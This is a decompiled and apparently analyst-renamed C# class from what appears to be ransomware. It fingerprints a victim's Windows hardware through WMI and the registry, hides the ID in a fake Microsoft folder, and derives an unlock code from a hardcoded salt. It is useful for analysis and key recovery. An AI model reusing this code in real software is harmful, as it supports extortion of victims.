using System;
using System.Collections.Generic;
using System.Management;
using System.Security.Cryptography;
using Microsoft.Win32;

// Token: 0x02000003 RID: 3
public static class VictimIdentity  // was 1DAEE91E
{
	// Token: 0x17000001 RID: 1
	// (get) Token: 0x0600000A RID: 10 RVA: 0x00002066 File Offset: 0x00000466
	public static string CodeSalt  // was 5E97EDA5
	{
		get
		{
			return "KernX_Lab";
		}
	}

	// Token: 0x0600000B RID: 11 RVA: 0x0016CE90 File Offset: 0x0016B290
	public static string GetVictimId()  // was C2B969AB
	{
		string result;
		try
		{
			string storedValue = VictimIdentity.ReadStoredId();
			if (VictimIdentity.IsPrefixedId(storedValue))
			{
				result = CallProxy.Targets[296 /*Substring(start)*/](storedValue, CallProxy.Targets[214 /*String.Length*/]("HW:"));
			}
			else if (VictimIdentity.IsEightHexChars(storedValue))
			{
				Program.LogEvent("hardware id: legacy value kept");
				result = storedValue;
			}
			else
			{
				string hardwareId = VictimIdentity.ComputeHardwareId();
				if (hardwareId != null)
				{
					VictimIdentity.StoreId(hardwareId);
					result = hardwareId;
				}
				else
				{
					string machineGuidId = VictimIdentity.ComputeMachineGuidId();
					if (machineGuidId != null)
					{
						Program.LogEvent("hardware id: WMI unavailable, MachineGuid used");
						VictimIdentity.StoreId(machineGuidId);
						result = machineGuidId;
					}
					else
					{
						string randomId = VictimIdentity.CreateRandomId();
						Program.LogEvent(CallProxy.Targets[2 /*Concat2*/]("hardware id: random fallback ", randomId));
						VictimIdentity.StoreId(randomId);
						result = randomId;
					}
				}
			}
		}
		catch (Exception ex)
		{
			Program.LogEvent(CallProxy.Targets[2 /*Concat2*/]("hardware id failed: ", CallProxy.Targets[228 /*Exception.Message*/](ex)));
			result = "00000000";
		}
		return result;
	}

	// Token: 0x0600000C RID: 12 RVA: 0x0016CFC0 File Offset: 0x0016B3C0
	public static string ComputeUnlockCode(string victimId)  // was 153D7D9E
	{
		if (CallProxy.Targets[109 /*IsNullOrEmpty*/](victimId))
		{
			victimId = "00000000";
		}
		string saltedId = StringShim.Concat(StringShim.ChangeCase(StringShim.Trim(victimId)), VictimIdentity.CodeSalt);
		string code;
		using (SHA256 sha = CallProxy.Targets[198 /*SHA256.Create*/]())
		{
			code = CallProxy.Targets[332 /*ToUpper*/](CallProxy.Targets[37 /*Substring*/](CallProxy.Targets[428 /*String.Replace*/](CallProxy.Targets[130 /*BitConverter.ToString*/](CallProxy.Targets[429 /*ComputeHash*/](sha, CallProxy.Targets[305 /*Encoding.GetBytes*/](CallProxy.Targets[136 /*Encoding.UTF8*/](), saltedId))), "-", ""), 0, 8));
		}
		return code;
	}

	// Token: 0x0600000D RID: 13 RVA: 0x0016D0C0 File Offset: 0x0016B4C0
	private static string ComputeHardwareId()  // was A1AAAD0A
	{
		List<string> hardwareParts = new List<string>();
		VictimIdentity.AddIfUsable(hardwareParts, VictimIdentity.QueryWmiString("SELECT ProcessorId FROM Win32_Processor", "ProcessorId"));
		VictimIdentity.AddIfUsable(hardwareParts, VictimIdentity.QueryWmiString("SELECT SerialNumber FROM Win32_BaseBoard", "SerialNumber"));
		VictimIdentity.AddIfUsable(hardwareParts, VictimIdentity.QueryWmiString("SELECT SerialNumber FROM Win32_BIOS", "SerialNumber"));
		VictimIdentity.AddIfUsable(hardwareParts, VictimIdentity.QueryWmiString("SELECT UUID FROM Win32_ComputerSystemProduct", "UUID"));
		VictimIdentity.AddIfUsable(hardwareParts, VictimIdentity.ReadMachineGuid());
		if (hardwareParts.Count == 0)
		{
			return null;
		}
		return VictimIdentity.HashToIdHex(StringShim.Join("|", hardwareParts));
	}

	// Token: 0x0600000E RID: 14 RVA: 0x0016D150 File Offset: 0x0016B550
	private static string ComputeMachineGuidId()  // was B0870514
	{
		string machineGuid = VictimIdentity.ReadMachineGuid();
		if (!VictimIdentity.IsUsableHardwareValue(machineGuid))
		{
			return null;
		}
		return VictimIdentity.HashToIdHex(StringShim.Concat("machine-guid|", machineGuid));
	}

	// Token: 0x0600000F RID: 15 RVA: 0x0016D180 File Offset: 0x0016B580
	private static string QueryWmiString(string query, string propertyName)  // was 6F3C6727
	{
		try
		{
			object scope = CallProxy.Targets[387 /*new ManagementScope*/]("\\\\.\\root\\cimv2");
			ManagementOptionsShim.SetTimeout(ManagementScopeShim.GetOptions(scope), CallProxy.Targets[251 /*TimeSpan.FromSeconds*/](5.0));
			ObjectQuery objectQuery = CallProxy.Targets[431 /*new ObjectQuery*/](query);
			object optionsObject = CallProxy.Targets[97 /*new EnumerationOptions*/]();
			ManagementOptionsShim.SetTimeout(optionsObject, CallProxy.Targets[251 /*TimeSpan.FromSeconds*/](5.0));
			EnumerationOptions enumerationOptions = optionsObject;
			using (ManagementObjectSearcher managementObjectSearcher = ManagementObjectSearcherShim.Create(scope, objectQuery, enumerationOptions))
			{
				using (ManagementObjectCollection managementObjectCollection = CallProxy.Targets[314 /*searcher.Get*/](managementObjectSearcher))
				{
					using (ManagementObjectCollection.ManagementObjectEnumerator managementObjectEnumerator = CallProxy.Targets[50 /*GetEnumerator*/](managementObjectCollection))
					{
						while (managementObjectEnumerator.MoveNext())
						{
							ManagementBaseObject managementBaseObject = managementObjectEnumerator.Current;
							ManagementObject managementObject = (ManagementObject)managementBaseObject;
							using (managementObject)
							{
								object rawValue = CallProxy.Targets[190 /*WMI indexer*/](managementObject, propertyName);
								string value = ((rawValue == null) ? null : CallProxy.Targets[178 /*Trim*/](CallProxy.Targets[437 /*Object.ToString*/](rawValue)));
								if (VictimIdentity.IsUsableHardwareValue(value))
								{
									return value;
								}
							}
						}
					}
				}
			}
		}
		catch (Exception ex)
		{
			Program.LogEvent(CallProxy.Targets[7 /*Concat4*/]("wmi ", propertyName, " failed: ", CallProxy.Targets[228 /*Exception.Message*/](ex)));
		}
		return null;
	}

	// Token: 0x06000010 RID: 16 RVA: 0x0016D3C0 File Offset: 0x0016B7C0
	private static string ReadMachineGuid()  // was 7AA2C9B2
	{
		string guid;
		try
		{
			using (RegistryKey baseKey = CallProxy.Targets[125 /*OpenBaseKey*/](RegistryHive.LocalMachine, RegistryView.Registry64))
			{
				using (RegistryKey cryptographyKey = CallProxy.Targets[134 /*OpenSubKey*/](baseKey, "SOFTWARE\\Microsoft\\Cryptography"))
				{
					object rawGuid = ((cryptographyKey == null) ? null : CallProxy.Targets[272 /*GetValue*/](cryptographyKey, "MachineGuid"));
					guid = ((rawGuid == null) ? null : CallProxy.Targets[178 /*Trim*/](CallProxy.Targets[437 /*Object.ToString*/](rawGuid)));
				}
			}
		}
		catch (Exception ex)
		{
			Program.LogEvent(CallProxy.Targets[2 /*Concat2*/]("machine guid read failed: ", CallProxy.Targets[228 /*Exception.Message*/](ex)));
			guid = null;
		}
		return guid;
	}

	// Token: 0x06000011 RID: 17 RVA: 0x0016BA88 File Offset: 0x00169E88
	private static void AddIfUsable(List<string> parts, string value)  // was 1638E1B5
	{
		if (!VictimIdentity.IsUsableHardwareValue(value))
		{
			return;
		}
		parts.Add(CallProxy.Targets[385 /*ToLower*/](CallProxy.Targets[178 /*Trim*/](value)));
	}

	// Token: 0x06000012 RID: 18 RVA: 0x0016D4F4 File Offset: 0x0016B8F4
	private static bool IsUsableHardwareValue(string rawValue)  // was C222B3A1
	{
		if (CallProxy.Targets[109 /*IsNullOrEmpty*/](rawValue))
		{
			return false;
		}
		string trimmed = StringShim.Trim(rawValue);
		if (CallProxy.Targets[215 /*String.Length*/](trimmed) < 4)
		{
			return false;
		}
		if (VictimIdentity.PlaceholderValues.Contains(trimmed))
		{
			return false;
		}
		bool hasRealCharacter = false;
		string chars = trimmed;
		for (int i = 0; i < CallProxy.Targets[215 /*String.Length*/](chars); i++)
		{
			char c = StringShim.GetChar(chars, i);
			if (c != '0' && c != 'F' && c != 'f' && c != '-' && c != ' ')
			{
				hasRealCharacter = true;
				break;
			}
		}
		return hasRealCharacter;
	}

	// Token: 0x06000013 RID: 19 RVA: 0x0016D5B0 File Offset: 0x0016B9B0
	private static string HashToIdHex(string input)  // was EB211810
	{
		string id;
		using (SHA256 sha = CallProxy.Targets[198 /*SHA256.Create*/]())
		{
			id = CallProxy.Targets[385 /*ToLower*/](CallProxy.Targets[428 /*String.Replace*/](CallProxy.Targets[435 /*BitConverter.ToString(range)*/](CallProxy.Targets[429 /*ComputeHash*/](sha, CallProxy.Targets[305 /*Encoding.GetBytes*/](CallProxy.Targets[136 /*Encoding.UTF8*/](), input)), 0, 4), "-", ""));
		}
		return id;
	}

	// Token: 0x06000014 RID: 20 RVA: 0x0016D66C File Offset: 0x0016BA6C
	private static string CreateRandomId()  // was 9A2DEA8F
	{
		byte[] randomBytes = new byte[4];
		using (RandomNumberGenerator randomNumberGenerator = CallProxy.Targets[175 /*RandomNumberGenerator.Create*/]())
		{
			CallProxy.Targets[346 /*GetBytes(fill)*/](randomNumberGenerator, randomBytes);
		}
		return StringShim.ChangeCase(StringShim.Replace(BitConverterShim.ToString(randomBytes), "-", ""));
	}

	// Token: 0x06000015 RID: 21 RVA: 0x0016BAC8 File Offset: 0x00169EC8
	private static bool IsPrefixedId(string value)  // was 29A6399E
	{
		return !CallProxy.Targets[115 /*IsNullOrEmpty*/](value) && StringShim.StartsWith(value, "HW:", StringComparison.Ordinal) && VictimIdentity.IsEightHexChars(StringShim.Substring(value, CallProxy.Targets[214 /*String.Length*/]("HW:")));
	}

	// Token: 0x06000016 RID: 22 RVA: 0x0016D6EC File Offset: 0x0016BAEC
	private static bool IsEightHexChars(string value)  // was 239665B3
	{
		if (CallProxy.Targets[115 /*IsNullOrEmpty*/](value) || CallProxy.Targets[215 /*String.Length*/](value) != 8)
		{
			return false;
		}
		for (int i = 0; i < CallProxy.Targets[215 /*String.Length*/](value); i++)
		{
			char c = StringShim.GetChar(value, i);
			if ((c < '0' || c > '9') && (c < 'a' || c > 'f') && (c < 'A' || c > 'F'))
			{
				return false;
			}
		}
		return true;
	}

	// Token: 0x06000017 RID: 23 RVA: 0x0016D798 File Offset: 0x0016BB98
	private static string ReadStoredId()  // was 8BBBCA97
	{
		string current = FileShim.ReadAllText(VictimIdentity.IdFilePath);
		if (!CallProxy.Targets[115 /*IsNullOrEmpty*/](current))
		{
			return current;
		}
		string legacy = FileShim.ReadAllText(VictimIdentity.LegacyIdFilePath);
		if (CallProxy.Targets[115 /*IsNullOrEmpty*/](legacy))
		{
			return CallProxy.Targets[340 /*String.Empty*/]();
		}
		VictimIdentity.WriteIdFile(legacy);
		Program.LogEvent("hardware id migrated from legacy path");
		return legacy;
	}

	// Token: 0x06000018 RID: 24 RVA: 0x0016BB20 File Offset: 0x00169F20
	private static void StoreId(string id)  // was F80C1FBB
	{
		VictimIdentity.WriteIdFile(CallProxy.Targets[2 /*Concat2*/]("HW:", id));
	}

	// Token: 0x06000019 RID: 25 RVA: 0x0016D80C File Offset: 0x0016BC0C
	private static void WriteIdFile(string content)  // was 03B46801
	{
		try
		{
			string directory = CallProxy.Targets[111 /*Path.GetDirectoryName*/](VictimIdentity.IdFilePath);
			if (!CallProxy.Targets[115 /*IsNullOrEmpty*/](directory))
			{
				CallProxy.Targets[260 /*Directory.CreateDirectory*/](directory);
			}
		}
		catch (Exception ex)
		{
			Program.LogEvent(CallProxy.Targets[2 /*Concat2*/]("hardware id directory failed: ", CallProxy.Targets[228 /*Exception.Message*/](ex)));
		}
		FileShim.WriteAllText(VictimIdentity.IdFilePath, content);
	}

	// Token: 0x04000006 RID: 6
	private const string CodeSaltValue = "KernX_Lab";  // was 963D2B3D

	// Token: 0x04000007 RID: 7
	private static readonly string IdFilePath = "C:\\ProgramData\\Microsoft\\Windows\\WinHost\\sys_id.dat";  // was A7B53CA1

	// Token: 0x04000008 RID: 8
	private static readonly string LegacyIdFilePath = "C:\\ProgramData\\KernX\\sys_id.dat";  // was EA880500

	// Token: 0x04000009 RID: 9
	private const string IdPrefix = "HW:";  // was 7325B72E

	// Token: 0x0400000A RID: 10
	private const int IdLength = 8;  // was 1F1E1004

	// Token: 0x0400000B RID: 11
	private const int IdByteCount = 4;  // was 2E9C399A

	// Token: 0x0400000C RID: 12
	private const int WmiTimeoutSeconds = 5;  // was 36BE3806

	// Token: 0x0400000D RID: 13
	private const string WmiScopePath = "\\\\.\\root\\cimv2";  // was 05886230

	// Token: 0x0400000E RID: 14
	private const string ProcessorIdQuery = "SELECT ProcessorId FROM Win32_Processor";  // was 4818E3A0

	// Token: 0x0400000F RID: 15
	private const string BaseBoardSerialQuery = "SELECT SerialNumber FROM Win32_BaseBoard";  // was CE8016AA

	// Token: 0x04000010 RID: 16
	private const string BiosSerialQuery = "SELECT SerialNumber FROM Win32_BIOS";  // was 7627F305

	// Token: 0x04000011 RID: 17
	private const string SystemUuidQuery = "SELECT UUID FROM Win32_ComputerSystemProduct";  // was D8279504

	// Token: 0x04000012 RID: 18
	private const string CryptographyKeyPath = "SOFTWARE\\Microsoft\\Cryptography";  // was 0BA766A1

	// Token: 0x04000013 RID: 19
	private const string MachineGuidValueName = "MachineGuid";  // was D03F2696

	// Token: 0x04000014 RID: 20
	private static readonly HashSet<string> PlaceholderValues = new HashSet<string>(CallProxy.Targets[102 /*StringComparer*/]())  // was B3A09CBC
	{
		"0", "none", "unknown", "default string", "to be filled by o.e.m.", "system serial number", "base board serial number", "not specified", "not applicable", "n/a",
		"na", "oem", "chassis serial number", "asset tag"
	};
}
